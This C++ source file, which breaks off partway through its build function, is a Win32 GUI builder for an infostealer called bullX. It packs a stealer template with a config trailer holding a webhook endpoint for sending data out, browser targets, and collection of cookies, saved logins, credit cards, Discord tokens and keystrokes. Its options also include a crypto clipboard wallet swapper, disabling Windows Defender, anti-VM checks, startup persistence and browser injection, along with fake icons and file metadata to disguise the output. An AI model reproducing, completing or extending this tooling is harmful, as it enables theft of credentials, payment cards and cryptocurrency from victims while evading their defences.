// bullX builder v2 — black/red Win32 packer for staler.exe, five pages:
// Setting (webhook + send test, icon, backdoor, bundle key, assembly info),
// Wallet Swapper, Option Of Steale (targets, collect, actions), Build, About.
// Appends a v2 config trailer to the template:
//   [key:32][flags:u16 LE][act:u32 LE][icon:u8][wallet_on:u8][wallets:4*64]
//   [backdoor:64][meta:8*64][endpoint utf8][ep_len:u16 LE]["BULLXCF2"]
// flags bits 0..3 = cookies/logins/cards/discord, 8..13 = the six browsers.
// act bits 0..7 = kill discord / anti debug-vm / disable defender / fake error /
// startup / hide console / inject browser / inject discord.
// staler.exe reads its own exe at startup; BULLXCF2 wins over v1 BULLXCFG.

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX

#ifndef EM_SETCUEBANNER
#define EM_SETCUEBANNER 0x1501
#endif

#include <windows.h>
#include <shellapi.h>
#include <winhttp.h>
#include <commdlg.h>

#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <cwctype>
#include <filesystem>
#include <optional>
#include <string>
#include <vector>

#include "binder.h"
#include "theme.h"

namespace fs = std::filesystem;

namespace {

constexpr int W = 980;
constexpr int H = 680;
// bits 0..4 collect (keylog on 4), 8..13 browser targets
constexpr uint16_t kDefaultFlags = 0x3F1F;

constexpr int kBrowserCount = 6;
const wchar_t* const kBrowserNames[kBrowserCount] = {L"CHROME", L"EDGE", L"BRAVE",
                                                     L"VIVALDI", L"CHROMIUM", L"OPERA"};
const int kBrowserIds[kBrowserCount] = {401, 402, 403, 404, 405, 406};
bool g_browserOn[kBrowserCount] = {true, true, true, true, true, true};

constexpr int kCollectCount = 5;
const wchar_t* const kCollectNames[kCollectCount] = {L"COOKIES", L"LOGINS", L"CARDS",
                                                     L"DISCORD", L"KEYLOG"};
const int kCollectIds[kCollectCount] = {411, 412, 413, 414, 415};
bool g_collectOn[kCollectCount] = {true, true, true, true, true};

// 301..310; index 0 and 9 live on Setting/Wallet pages, 1..8 are the actions.
constexpr int kCheckCount = 10;
const wchar_t* const kCheckNames[kCheckCount] = {
    L"Enable Icon",           L"Kill victim Discord Client", L"Anti Debug / VM",
    L"Disable Windows Defender", L"Add a fake Error",        L"Add file to startup",
    L"Hide console for victim", L"Inject into all Browser",  L"Inject in all Discord Client",
    L"Enable Wallet Swap"};
bool g_chk[kCheckCount] = {};

constexpr int kMetaCount = 8;
const wchar_t* const kMetaCues[kMetaCount] = {
    L"Enter Company here",        L"Enter File Description here", L"Enter File Version here",
    L"Enter Internal Name here",  L"Enter Original Filename here", L"Enter Product Name here",
    L"Enter Product Version here", L"Enter Legal Copyright here"};

const wchar_t* const kNavNames[5] = {L"Setting", L"Wallet Swapper", L"Option Of Steale",
                                     L"Build", L"About"};
constexpr int kNavTop = 158;
constexpr int kNavStep = 52;
constexpr int kNavH = 40;

HINSTANCE g_inst = nullptr;
HWND g_hwnd = nullptr;
int g_page = 0;

HWND g_editWebhook = nullptr;
HWND g_editIcon = nullptr;
HWND g_editBackdoor = nullptr;
HWND g_editKey = nullptr;
HWND g_editOut = nullptr;
HWND g_editMeta[kMetaCount] = {};
HWND g_editWallet[4] = {};

std::vector<HWND> g_pg[5];
std::vector<HWND> g_edits;

HBRUSH g_bgBrush = nullptr;
HBRUSH g_inputBrush = nullptr;
HBRUSH g_focusBrush = nullptr;

std::vector<std::wstring> g_log;

// ---------------------------------------------------------------- text/io

std::wstring trim(std::wstring s) {
    size_t a = 0, b = s.size();
    while (a < b && std::iswspace(s[a])) ++a;
    while (b > a && std::iswspace(s[b - 1])) --b;
    return s.substr(a, b - a);
}

std::string to_utf8(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string s((size_t)n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), s.data(), n, nullptr, nullptr);
    return s;
}

std::wstring get_text(HWND e, int cap) {
    std::wstring s((size_t)cap, L'\0');
    const int n = (int)SendMessageW(e, WM_GETTEXT, (WPARAM)cap, (LPARAM)s.data());
    s.resize(n > 0 ? (size_t)n : 0);
    return s;
}

int hex_val(wchar_t c) {
    if (c >= L'0' && c <= L'9') return (int)(c - L'0');
    if (c >= L'a' && c <= L'f') return (int)(c - L'a') + 10;
    if (c >= L'A' && c <= L'F') return (int)(c - L'A') + 10;
    return -1;
}

std::vector<uint8_t> hex_decode(const std::wstring& s) {
    std::vector<uint8_t> out;
    if (s.size() % 2 != 0) return out;
    for (size_t i = 0; i + 1 < s.size(); i += 2) {
        int hi = hex_val(s[i]), lo = hex_val(s[i + 1]);
        if (hi < 0 || lo < 0) return {};
        out.push_back((uint8_t)((hi << 4) | lo));
    }
    return out;
}

std::optional<std::vector<uint8_t>> read_file_bytes(const std::wstring& path) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return std::nullopt;
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || sz.QuadPart > (256LL << 20)) {
        CloseHandle(h);
        return std::nullopt;
    }
    std::vector<uint8_t> buf((size_t)sz.QuadPart);
    size_t off = 0;
    while (off < buf.size()) {
        DWORD got = 0;
        DWORD want = (DWORD)std::min<size_t>(buf.size() - off, 1u << 20);
        if (!ReadFile(h, buf.data() + off, want, &got, nullptr) || got == 0) {
            CloseHandle(h);
            return std::nullopt;
        }
        off += got;
    }
    CloseHandle(h);
    return buf;
}

bool write_file_bytes(const fs::path& p, const std::vector<uint8_t>& data) {
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD put = 0;
    BOOL ok = WriteFile(h, data.data(), (DWORD)data.size(), &put, nullptr);
    CloseHandle(h);
    return ok && (size_t)put == data.size();
}

fs::path module_dir() {
    wchar_t exe[MAX_PATH]{};
    DWORD n = GetModuleFileNameW(nullptr, exe, MAX_PATH);
    if (n == 0) return fs::current_path();
    return fs::path(exe).parent_path();
}

void log_line(const std::wstring& s) {
    g_log.push_back(s);
    if (g_log.size() > 20) g_log.erase(g_log.begin());
}

void redraw_log() {
    if (!g_hwnd) return;
    InvalidateRect(g_hwnd, nullptr, FALSE);
    UpdateWindow(g_hwnd);
}

// ---------------------------------------------------------------- packer

constexpr char kMagicV1[8] = {'B', 'U', 'L', 'L', 'X', 'C', 'F', 'G'};
constexpr char kMagicV2[8] = {'B', 'U', 'L', 'L', 'X', 'C', 'F', '2'};
// key32 + flags2 + act4 + icon1 + walleton1 + wallets256 + backdoor64 + meta512
constexpr size_t kV2Fixed = 32 + 2 + 4 + 1 + 1 + 256 + 64 + 512;

struct BuildOpts {
    std::wstring key_hex;
    std::string endpoint;
    uint16_t flags = kDefaultFlags;
    uint32_t act = 0;
    uint8_t icon_on = 0;
    uint8_t wallet_on = 0;
    std::string wallets[4];
    std::string backdoor;
    std::string meta[kMetaCount];
};

void strip_trailer(std::vector<uint8_t>& data) {
    if (data.size() < 44) return;
    const size_t size = data.size();
    if (size >= kV2Fixed + 10 &&
        std::memcmp(data.data() + size - 8, kMagicV2, 8) == 0) {
        const size_t ep = (size_t)data[size - 10] | ((size_t)data[size - 9] << 8);
        const size_t total = kV2Fixed + 2 + ep + 8;
        if (size >= total) data.resize(size - total);
        return;
    }
    if (std::memcmp(data.data() + size - 8, kMagicV1, 8) == 0) {
        const size_t ep = (size_t)data[size - 10] | ((size_t)data[size - 9] << 8);
        const size_t total = 32 + 2 + 2 + ep + 8;
        if (size >= total) data.resize(size - total);
    }
}

void append_fixed(std::vector<uint8_t>& out, const std::string& s, size_t width) {
    const size_t n = std::min(s.size(), width);
    out.insert(out.end(), s.begin(), s.begin() + (std::ptrdiff_t)n);
    out.insert(out.end(), width - n, 0);
}

void append_le16(std::vector<uint8_t>& out, uint16_t v) {
    out.push_back((uint8_t)(v & 0xFF));
    out.push_back((uint8_t)(v >> 8));
}

void append_le32(std::vector<uint8_t>& out, uint32_t v) {
    for (int i = 0; i < 4; ++i) out.push_back((uint8_t)((v >> (8 * i)) & 0xFF));
}

bool build_exe(const fs::path& tmpl, const fs::path& out, const BuildOpts& o,
               std::wstring& err) {
    std::wstring key_hex = trim(o.key_hex);
    if (key_hex.empty()) key_hex = std::wstring(64, L'0');
    if (key_hex.size() != 64) {
        err = L"key must be 64 hex chars";
        return false;
    }
    std::vector<uint8_t> key = hex_decode(key_hex);
    if (key.size() != 32) {
        err = L"key has non-hex characters";
        return false;
    }
    if (o.endpoint.size() > 2000) {
        err = L"endpoint too long";
        return false;
    }
    auto data = read_file_bytes(tmpl.wstring());
    if (!data) {
        err = L"template staler.exe not found";
        return false;
    }
    strip_trailer(*data);

    data->insert(data->end(), key.begin(), key.end());
    append_le16(*data, o.flags);
    append_le32(*data, o.act);
    data->push_back(o.icon_on);
    data->push_back(o.wallet_on);
    for (int i = 0; i < 4; ++i) append_fixed(*data, o.wallets[i], 64);
    append_fixed(*data, o.backdoor, 64);
    for (int i = 0; i < kMetaCount; ++i) append_fixed(*data, o.meta[i], 64);
    data->insert(data->end(), o.endpoint.begin(), o.endpoint.end());
    append_le16(*data, (uint16_t)o.endpoint.size());
    data->insert(data->end(), kMagicV2, kMagicV2 + 8);

    fs::path tmp = out;
    tmp += L".tmp";
    if (!write_file_bytes(tmp, *data)) {
        err = L"cannot write output";
        return false;
    }
    if (!MoveFileExW(tmp.c_str(), out.c_str(), MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH)) {
        std::error_code ec;
        fs::remove(tmp, ec);
        err = L"cannot replace output (is it running?)";
        return false;
    }
    return true;
}

uint16_t flags_from_ui() {
    uint16_t f = 0;
    for (int i = 0; i < kCollectCount; ++i)
        if (g_collectOn[i]) f |= (uint16_t)(1u << i);
    for (int i = 0; i < kBrowserCount; ++i)
        if (g_browserOn[i]) f |= (uint16_t)(1u << (8 + i));
    return f;
}

// check ids 302..309 -> act bits 0..7
uint32_t act_from_ui() {
    uint32_t a = 0;
    for (int i = 1; i <= 8; ++i)
        if (g_chk[i]) a |= (1u << (i - 1));
    return a;
}

// ---------------------------------------------------------------- send test

std::wstring lower(std::wstring s) {
    for (auto& c : s) c = (wchar_t)std::towlower(c);
    return s;
}

void send_test() {
    const std::wstring url = trim(get_text(g_editWebhook, 2048));
    if (url.empty()) {
        log_line(L"test: webhook empty");
        redraw_log();
        return;
    }
    URL_COMPONENTS uc{};
    uc.dwStructSize = sizeof(uc);
    wchar_t host[256]{}, path[1024]{}, extra[1024]{};
    uc.lpszHostName = host;
    uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path;
    uc.dwUrlPathLength = 1024;
    uc.lpszExtraInfo = extra;
    uc.dwExtraInfoLength = 1024;
    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &uc)) {
        log_line(L"test: bad url");
        redraw_log();
        return;
    }
    std::wstring target = path;
    target += extra;
    const std::wstring host_l = lower(host);
    const std::wstring target_l = lower(target);
    const bool discord = host_l.find(L"discord") != std::wstring::npos ||
                         target_l.find(L"/api/webhooks/") != std::wstring::npos;

    HINTERNET h = WinHttpOpen(L"bullX-builder/2.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                              WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!h) {
        log_line(L"test: winhttp open failed");
        redraw_log();
        return;
    }
    WinHttpSetTimeouts(h, 8000, 8000, 8000, 8000);

    std::string body;
    std::wstring headers;
    if (discord) {
        body = "{\"content\":\"bullX builder test - endpoint ok\"}";
        headers = L"Content-Type: application/json";
    }

    std::wstring result = L"test: fail";
    HINTERNET c = WinHttpConnect(h, host, uc.nPort, 0);
    if (c) {
        const DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
        HINTERNET r = WinHttpOpenRequest(c, L"POST", target.c_str(), nullptr, WINHTTP_NO_REFERER,
                                         WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
        if (r) {
            const char* send_body = discord ? body.c_str() : nullptr;
            const DWORD send_len = discord ? (DWORD)body.size() : 0;
            if (WinHttpSendRequest(r, discord ? headers.c_str() : nullptr, discord ? (DWORD)-1 : 0,
                                   (LPVOID)send_body, send_len, send_len, 0) &&
                WinHttpReceiveResponse(r, nullptr)) {
                DWORD status = 0, len = sizeof(status);
                if (WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                        nullptr, &status, &len, nullptr))
                    result = L"test: HTTP " + std::to_wstring(status) +
                             ((status >= 200 && status < 300) ? L" ok" : L" rejected");
                else
                    result = L"test: no response";
            } else {
                result = L"test: send failed";
            }
            WinHttpCloseHandle(r);
        }
        WinHttpCloseHandle(c);
    }
    WinHttpCloseHandle(h);
    log_line(result);
    redraw_log();
}

// ---------------------------------------------------------------- icon picker

void pick_icon() {
    wchar_t file[MAX_PATH] = L"";
    const std::wstring cur = trim(get_text(g_editIcon, MAX_PATH));
    if (!cur.empty()) wcsncpy(file, cur.c_str(), MAX_PATH - 1);

    OPENFILENAMEW ofn{};
    ofn.lStructSize = sizeof(ofn);
    ofn.hwndOwner = g_hwnd;
    ofn.lpstrFilter = L"Icons (*.ico)\0*.ico\0All files (*.*)\0*.*\0";
    ofn.lpstrFile = file;
    ofn.nMaxFile = MAX_PATH;
    ofn.lpstrTitle = L"Pick icon";
    ofn.Flags = OFN_FILEMUSTEXIST | OFN_PATHMUSTEXIST | OFN_NOCHANGEDIR;
    if (GetOpenFileNameW(&ofn)) {
        SendMessageW(g_editIcon, WM_SETTEXT, 0, (LPARAM)file);
        log_line(L"icon: " + std::wstring(file));
        redraw_log();
    }
}

// ---------------------------------------------------------------- ui pieces

HWND make_edit(HWND parent, int id, int x, int y, int w, int h, int maxlen,
               const wchar_t* cue) {
    HWND e = CreateWindowExW(0, L"EDIT", L"",
                             WS_CHILD | WS_VISIBLE | ES_LEFT | ES_AUTOHSCROLL,
                             x, y, w, h, parent, (HMENU)(INT_PTR)id, g_inst, nullptr);
    SendMessageW(e, WM_SETFONT, (WPARAM)g_fontInput, TRUE);
    SendMessageW(e, EM_SETLIMITTEXT, (WPARAM)maxlen, 0);
    SendMessageW(e, EM_SETMARGINS, EC_LEFTMARGIN | EC_RIGHTMARGIN, MAKELPARAM(10, 10));
    if (cue) SendMessageW(e, EM_SETCUEBANNER, TRUE, (LPARAM)cue);
    g_edits.push_back(e);
    return e;
}

HWND make_check(HWND parent, int id, int x, int y, int w, int h) {
    return CreateWindowExW(0, L"BUTTON", L"",
                           WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
                           x, y, w, h, parent, (HMENU)(INT_PTR)id, g_inst, nullptr);
}

HWND make_toggle(HWND parent, int id, const wchar_t* label, int x, int y, int w, int h) {
    HWND b = CreateWindowExW(0, L"BUTTON", label,
                             WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
                             x, y, w, h, parent, (HMENU)(INT_PTR)id, g_inst, nullptr);
    SendMessageW(b, WM_SETFONT, (WPARAM)g_fontCheck, TRUE);
    return b;
}

HWND make_button(HWND parent, int id, const wchar_t* label, int x, int y, int w, int h) {
    HWND b = CreateWindowExW(0, L"BUTTON", label,
                             WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
                             x, y, w, h, parent, (HMENU)(INT_PTR)id, g_inst, nullptr);
    SendMessageW(b, WM_SETFONT, (WPARAM)g_fontBtn, TRUE);
    return b;
}

void track(int page, HWND h) {
    g_pg[page].push_back(h);
}

void show_page(int page) {
    g_page = page;
    g_navTarget = (float)(kNavTop + page * kNavStep);
    g_fade = 0.f;
    for (int p = 0; p < 5; ++p)
        for (HWND h : g_pg[p]) ShowWindow(h, p == page ? SW_SHOW : SW_HIDE);
    ui_kick(g_hwnd);
    InvalidateRect(g_hwnd, nullptr, FALSE);
    UpdateWindow(g_hwnd);
}

// ---------------------------------------------------------------- hover
// child HWNDs eat WM_MOUSEMOVE, so rather than subclass every control we poll
// what is under the cursor on a light timer and invalidate only what moved.

bool on_page(HWND h, int page) {
    for (HWND x : g_pg[page])
        if (x == h) return true;
    return false;
}

void poll_hover(HWND hwnd) {
    POINT pt{};
    GetCursorPos(&pt);
    ScreenToClient(hwnd, &pt);

    HWND over = ChildWindowFromPointEx(hwnd, pt, CWP_SKIPINVISIBLE | CWP_SKIPDISABLED);
    if (over == hwnd || !over || !on_page(over, g_page)) over = nullptr;

    if (over != g_hover) {
        if (g_hover) InvalidateRect(g_hover, nullptr, FALSE);
        g_hover = over;
        if (g_hover) InvalidateRect(g_hover, nullptr, FALSE);
        ui_kick(hwnd);
    }

    int nav = -1;
    if (pt.x >= 0 && pt.x < kSide) {
        for (int i = 0; i < 5; ++i) {
            const int top = kNavTop + i * kNavStep;
            if (pt.y >= top && pt.y < top + kNavH) {
                nav = i;
                break;
            }
        }
    }
    if (nav != g_hoverNav) {
        g_hoverNav = nav;
        ui_kick(hwnd);
    }

    int btn = -1;
    if (pt.y >= 16 && pt.y <= 48) {
        if (std::abs(pt.x - (W - 92)) <= 15)
            btn = 0;
        else if (std::abs(pt.x - (W - 52)) <= 15)
            btn = 1;
    }
    if (btn != g_hoverBtn) {
        g_hoverBtn = btn;
        ui_kick(hwnd);
    }

    SetCursor(LoadCursorW(nullptr, (over || nav >= 0 || btn >= 0) ? IDC_HAND : IDC_ARROW));
}

// ---------------------------------------------------------------- paint
// frame/fill/text_at/label and every ui_* primitive live in theme.h

void draw_nav(HDC dc) {
    RECT side{0, 0, kSide, H};
    ui_grad(dc, side, kSideBg, RGB(11, 11, 14));
    RECT divider{kSide, 0, kSide + 1, H};
    fill(dc, divider, kLine);

    // logo — display face, red mark, dim word next to it
    ui_text(dc, g_fontDisplay, kRed, 24, 40, L"bullX");
    SIZE tw{};
    HGDIOBJ pick = SelectObject(dc, g_fontDisplay);
    GetTextExtentPoint32W(dc, L"bullX", 5, &tw);
    SelectObject(dc, pick);
    ui_text(dc, g_fontNav, kFaint, 24 + tw.cx + 10, 58, L"builder");

    // hover pill first, active pill over it — the active one rides g_navAnim so
    // it slides instead of jumping when the page changes
    if (g_hoverNav >= 0 && g_hoverNav != g_page) {
        const int y = kNavTop + g_hoverNav * kNavStep;
        RECT hp{14, y, kSide - 14, y + kNavH};
        ui_round_fill(dc, hp, 9.f, kPanel, g_navHoverT * 0.95f);
    }

    const int ay = (int)(g_navAnim + 0.5f);
    RECT ap{14, ay, kSide - 14, ay + kNavH};
    ui_grad(dc, ap, RGB(54, 17, 25), RGB(30, 12, 17), 9.f);
    ui_round_frame(dc, ap, 9.f, kRedDim, 1.f, 0.55f);
    RECT bar{18, ay + 11, 21, ay + kNavH - 11};
    fill(dc, bar, kRed);

    for (int i = 0; i < 5; ++i) {
        const int y = kNavTop + i * kNavStep;
        COLORREF c = kDim;
        if (i == g_page)
            c = kText;
        else if (i == g_hoverNav)
            c = ui_lerp(kDim, kText, g_navHoverT);
        RECT r{34, y, kSide - 18, y + kNavH};
        ui_text_l(dc, g_fontNav, c, r, kNavNames[i]);
    }

    // footer stamp
    ui_text(dc, g_fontLabel, kFaint, 24, H - 44, L"v2  /  BULLXCF2", 2);
}

void dot_glyph(HDC dc, int cx, int cy, int kind) {
    HPEN pen = CreatePen(PS_SOLID, 2, kBlack);
    HGDIOBJ old = SelectObject(dc, pen);
    if (kind == 0) {
        MoveToEx(dc, cx - 4, cy, nullptr);
        LineTo(dc, cx + 4, cy);
    } else {
        MoveToEx(dc, cx - 4, cy - 4, nullptr);
        LineTo(dc, cx + 4, cy + 4);
        MoveToEx(dc, cx + 4, cy - 4, nullptr);
        LineTo(dc, cx - 4, cy + 4);
    }
    SelectObject(dc, old);
    DeleteObject(pen);
}

void draw_title_buttons(HDC dc) {
    const int cy = 32;
    const int cx[2] = {W - 92, W - 52};
    const COLORREF base[2] = {kYellow, kRed};
    const COLORREF hot[2] = {RGB(255, 214, 110), kRedHot};
    for (int i = 0; i < 2; ++i) {
        const float t = (g_hoverBtn == i) ? g_btnHoverT : 0.f;
        const int r = (int)(10 + 2 * t + 0.5f);
        RECT rc{cx[i] - r, cy - r, cx[i] + r, cy + r};
        ui_round_fill(dc, rc, (float)r, ui_lerp(base[i], hot[i], t));
        if (t > 0.4f) dot_glyph(dc, cx[i], cy, i);
    }
}

void draw_setting(HDC dc) {
    ui_header(dc, L"Setting", L"where the bundle lands, and what the output file claims to be");
    label(dc, kContentX, 132, L"WEBHOOK  /  URL OR DISCORD WEBHOOK");
    label(dc, kContentX, 216, L"ICON  /  .ICO STAMPED ONTO THE OUTPUT");
    label(dc, kContentX, 348, L"BACKDOOR NAME  /  STARTUP + FAKE ERROR FILE");
    label(dc, kContentX + kColW + kColGap, 348, L"BUNDLE KEY  /  64 HEX  /  OPTIONAL");
    label(dc, kContentX, 446, L"ASSEMBLY INFO  /  STAMPED ONTO THE OUTPUT");
}

void draw_wallet(HDC dc) {
    ui_header(dc, L"Wallet Swapper", L"clipboard swap on send - outgoing addresses get replaced");
    label(dc, kContentX, 190, L"BITCOIN  /  BTC");
    label(dc, kContentX + kColW + kColGap, 190, L"ETHEREUM  /  ETH");
    label(dc, kContentX, 294, L"USDT  /  TRC20");
    label(dc, kContentX + kColW + kColGap, 294, L"USDT  /  ERC20");
    ui_text(dc, g_fontBody, kFaint, kContentX, 396,
            L"the payload watches outgoing addresses and swaps them for these when enabled");
}

void draw_steal(HDC dc) {
    ui_header(dc, L"Option Of Steale", L"what gets read, from which profiles, and what rides along");
    label(dc, kContentX, 132, L"TARGETS  /  BROWSERS");
    label(dc, kContentX, 222, L"COLLECT  /  WHAT LANDS IN BUNDLE.ZIP");
    label(dc, kContentX, 312, L"ACTIONS  /  SHIPPED IN THE TRAILER");
    ui_text(dc, g_fontBody, kFaint, kContentX, 520,
            L"collect toggles open with the banner; targets gate which profiles get read");
    ui_text(dc, g_fontBody, kFaint, kContentX, 548,
            L"keylog rides a 15s capture window, foreground-aware, lands as keylog.txt");
}

void draw_build(HDC dc) {
    ui_header(dc, L"Build", L"staler.exe  ->  output    trailer BULLXCF2");
    RECT log_rc{kContentX, 240, kContentR, 596};
    ui_card(dc, log_rc, 12.f);
    int y = 260;
    for (size_t i = 0; i < g_log.size(); ++i) {
        const bool last = (i + 1 == g_log.size());
        if (last) {
            RECT bg{kContentX + 10, y - 3, kContentR - 10, y + 18};
            ui_round_fill(dc, bg, 5.f, kRedDeep, 0.55f);
        }
        ui_text_l(dc, g_fontLog, last ? kRedHot : kDim, {kContentX + 20, y, kContentR - 18, y + 20},
                  g_log[i].c_str());
        y += 22;
        if (y > 566) break;
    }
    if (g_log.empty())
        ui_text_l(dc, g_fontLog, kFaint, {kContentX + 20, y, kContentR - 18, y + 20},
                  L"> waiting for a build");
}

void draw_about(HDC dc) {
    ui_header(dc, L"About", L"what this build is and what it ships with");
    const wchar_t* lines[] = {
        L"packer for staler.exe - appends the BULLXCF2 config trailer",
        L"6 targets  /  5 collect sources  /  8 actions  /  wallet swap",
        L"template sits next to this exe as staler.exe",
        L"send test fires a real request from this machine",
        L"blank key ships as 64 zeros - the payload reads whatever it gets",
        L"bind merges a host and a payload into one exe from the Build page",
    };
    int y = 150;
    for (const wchar_t* l : lines) {
        RECT dot{kContentX, y + 7, kContentX + 6, y + 13};
        fill(dc, dot, kRedDim);
        ui_text(dc, g_fontBody, kDim, kContentX + 20, y, l);
        y += 40;
    }
    RECT card{kContentX, y + 10, kContentR, y + 74};
    ui_card(dc, card, 10.f);
    ui_text(dc, g_fontLabel, kFaint, kContentX + 18, y + 26, L"DISPLAY FACE", 2);
    ui_text(dc, g_fontBtn, kText, kContentX + 150, y + 22, ui_display_face());
}

// focus ring sits just outside the edit's own rect — child HWNDs paint over
// the parent, so anything inside the control would never be seen
void draw_focus(HDC dc) {
    for (HWND h : g_edits) {
        if (GetFocus() != h) continue;
        RECT rc{};
        GetWindowRect(h, &rc);
        MapWindowPoints(nullptr, g_hwnd, reinterpret_cast<POINT*>(&rc), 2);
        InflateRect(&rc, 3, 3);
        ui_round_frame(dc, rc, 8.f, kRed, 1.5f, 0.9f);
    }
}

void paint(HDC dc) {
    RECT whole{0, 0, W, H};
    fill(dc, whole, kBg);
    draw_nav(dc);
    draw_title_buttons(dc);
    switch (g_page) {
        case 0: draw_setting(dc); break;
        case 1: draw_wallet(dc); break;
        case 2: draw_steal(dc); break;
        case 3: draw_build(dc); break;
        default: draw_about(dc); break;
    }
    draw_focus(dc);
}

// ---------------------------------------------------------------- owner draw

std::wstring ctrl_text(HWND h, int cap) {
    std::wstring s((size_t)cap, L'\0');
    const int n = (int)SendMessageW(h, WM_GETTEXT, (WPARAM)cap, (LPARAM)s.data());
    s.resize(n > 0 ? (size_t)n : 0);
    return s;
}

bool is_hover(const DRAWITEMSTRUCT* dis) { return g_hover == dis->hwndItem; }

void draw_button(const DRAWITEMSTRUCT* dis) {
    HDC dc = dis->hDC;
    RECT r = dis->rcItem;
    const bool pressed = (dis->itemState & ODS_SELECTED) != 0;
    const bool big = dis->CtlID == 203;
    const float t = pressed ? 1.f : (is_hover(dis) ? g_hoverT : 0.f);
    const float rad = big ? 10.f : 8.f;

    COLORREF bg, fg, edge;
    if (big) {
        bg = ui_lerp(kRed, kRedHot, t);
        fg = kBlack;
        edge = kRedHot;
    } else if (pressed) {
        bg = kRed;
        fg = kBlack;
        edge = kRedHot;
    } else {
        bg = ui_lerp(kPanel, kPanelHi, t);
        fg = ui_lerp(kRed, kRedHot, t);
        edge = ui_lerp(kRedDim, kRed, t);
    }
    ui_round_fill(dc, r, rad, bg);
    ui_round_frame(dc, r, rad, edge, 1.f, pressed ? 1.f : 0.85f);
    ui_text_c(dc, g_fontBtn, fg, r, ctrl_text(dis->hwndItem, 64).c_str());
}

void draw_check(const DRAWITEMSTRUCT* dis, bool on) {
    HDC dc = dis->hDC;
    RECT r = dis->rcItem;
    const float t = is_hover(dis) ? g_hoverT : 0.f;
    // always cover the surface — an owner-drawn child keeps its own pixels
    // between parent repaints, so skipping this leaves stale rows behind
    fill(dc, r, kBg);
    if (t > 0.02f) ui_round_fill(dc, r, 7.f, kPanel, t * 0.8f);

    const int bh = 20;
    const int by = r.top + ((r.bottom - r.top) - bh) / 2;
    RECT box{r.left, by, r.left + bh, by + bh};
    if (on) {
        ui_round_fill(dc, box, 5.f, kRed);
        HPEN pen = CreatePen(PS_SOLID, 2, kBlack);
        HGDIOBJ old = SelectObject(dc, pen);
        MoveToEx(dc, box.left + 5, by + 10, nullptr);
        LineTo(dc, box.left + 9, by + 14);
        LineTo(dc, box.left + 15, by + 6);
        SelectObject(dc, old);
        DeleteObject(pen);
    } else {
        ui_round_frame(dc, box, 5.f, ui_lerp(kFaint, kRedDim, t), 1.5f);
    }

    RECT t2{r.left + bh + 10, r.top, r.right, r.bottom};
    ui_text_l(dc, g_fontCheck, on ? kText : ui_lerp(kDim, kText, t), t2,
              ctrl_text(dis->hwndItem, 96).c_str());
}

void draw_toggle(const DRAWITEMSTRUCT* dis, bool active) {
    HDC dc = dis->hDC;
    RECT r = dis->rcItem;
    const bool pressed = (dis->itemState & ODS_SELECTED) != 0;
    const float t = is_hover(dis) ? g_hoverT : 0.f;

    COLORREF fg;
    if (active) {
        ui_grad(dc, r, ui_lerp(kRed, kRedHot, pressed ? 1.f : t * 0.6f), kRedDim, 8.f);
        ui_round_frame(dc, r, 8.f, kRedHot, 1.f, 0.7f);
        fg = kBlack;
    } else {
        ui_round_fill(dc, r, 8.f, ui_lerp(kInput, kPanelHi, t));
        ui_round_frame(dc, r, 8.f, ui_lerp(kLine, kRedDim, t), 1.f);
        fg = ui_lerp(kDim, kText, t);
    }
    ui_text_c(dc, g_fontCheck, fg, r, ctrl_text(dis->hwndItem, 64).c_str());
}

void draw_item(const DRAWITEMSTRUCT* dis) {
    switch (dis->CtlID) {
        case 201:
        case 202:
        case 203:
            draw_button(dis);
            return;
        default: break;
    }
    if (dis->CtlID >= 301 && dis->CtlID <= 310) {
        draw_check(dis, g_chk[dis->CtlID - 301]);
        return;
    }
    for (int i = 0; i < kBrowserCount; ++i)
        if ((int)dis->CtlID == kBrowserIds[i]) {
            draw_toggle(dis, g_browserOn[i]);
            return;
        }
    for (int i = 0; i < kCollectCount; ++i)
        if ((int)dis->CtlID == kCollectIds[i]) {
            draw_toggle(dis, g_collectOn[i]);
            return;
        }
}

// ---------------------------------------------------------------- build action

void do_build() {
    BuildOpts o;
    o.key_hex = get_text(g_editKey, 256);
    o.endpoint = to_utf8(trim(get_text(g_editWebhook, 2048)));
    o.flags = flags_from_ui();
    o.act = act_from_ui();
    o.icon_on = g_chk[0] ? 1 : 0;
    o.wallet_on = g_chk[9] ? 1 : 0;
    for (int i = 0; i < 4; ++i) o.wallets[i] = to_utf8(trim(get_text(g_editWallet[i], 256)));
    o.backdoor = to_utf8(trim(get_text(g_editBackdoor, 256)));
    for (int i = 0; i < kMetaCount; ++i) o.meta[i] = to_utf8(trim(get_text(g_editMeta[i], 256)));

    const fs::path tmpl = module_dir() / L"staler.exe";
    std::wstring out_name = trim(get_text(g_editOut, 512));
    if (out_name.empty()) out_name = L"staler_out.exe";
    fs::path outp = out_name;
    if (outp.is_relative()) outp = module_dir() / outp;

